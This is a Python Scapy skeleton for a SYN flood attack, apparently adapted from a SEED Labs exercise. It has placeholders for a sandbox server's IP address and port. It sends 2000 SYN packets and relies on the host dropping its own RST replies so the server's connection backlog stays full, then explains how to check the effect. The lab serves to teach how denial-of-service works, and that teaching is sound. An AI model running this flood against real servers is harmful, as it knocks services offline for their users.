#!/usr/bin/env python3
"""
SYN Flooding Attack - Scapy skeleton (SEED Labs Task 1, adapted).
Fill in every @@@@ yourself - the values are specific to THIS sandbox,
not the ones in the PDF handout.
"""
from scapy.all import IP, TCP, RandShort, send

DST_IP   = "@@@@"   # the server's IP address you found with nmap
DST_PORT = "@@@@"   # the telnet port you found with nmap (NOT 23)
COUNT    = 2000      # increase if the backlog doesn't fill fast enough

# No source spoofing here, unlike the PDF handout: this sandbox's virtual
# network silently drops any packet whose source address isn't this
# machine's own real IP, so a forged source never actually leaves this
# host - the attack would look like it ran (no error) while nothing
# happens on the server.
#
# Instead, this machine is already configured (not something you need to
# set up) to drop its OWN outgoing TCP RST packets. That defeats the same
# problem the PDF's spoofing is meant to solve: every SYN below is sent
# from this host's real address, the server's unsolicited SYN-ACK replies
# come straight back here, and the kernel's automatic RST reply to each
# one - which would otherwise tear the half-open connection down as fast
# as it's created - never actually leaves the machine. The backlog fills
# and stays full.
for i in range(COUNT):
    pkt = IP(dst=DST_IP) / TCP(sport=RandShort(), dport=int(DST_PORT), flags="S")
    send(pkt, verbose=0)

print(f"Sent {COUNT} SYN packets to {DST_IP}:{DST_PORT}")
print("Now check (via SSH): ss -tn state syn-recv | wc -l  on the server,")
print("and try opening a brand new telnet connection from a third terminal.")
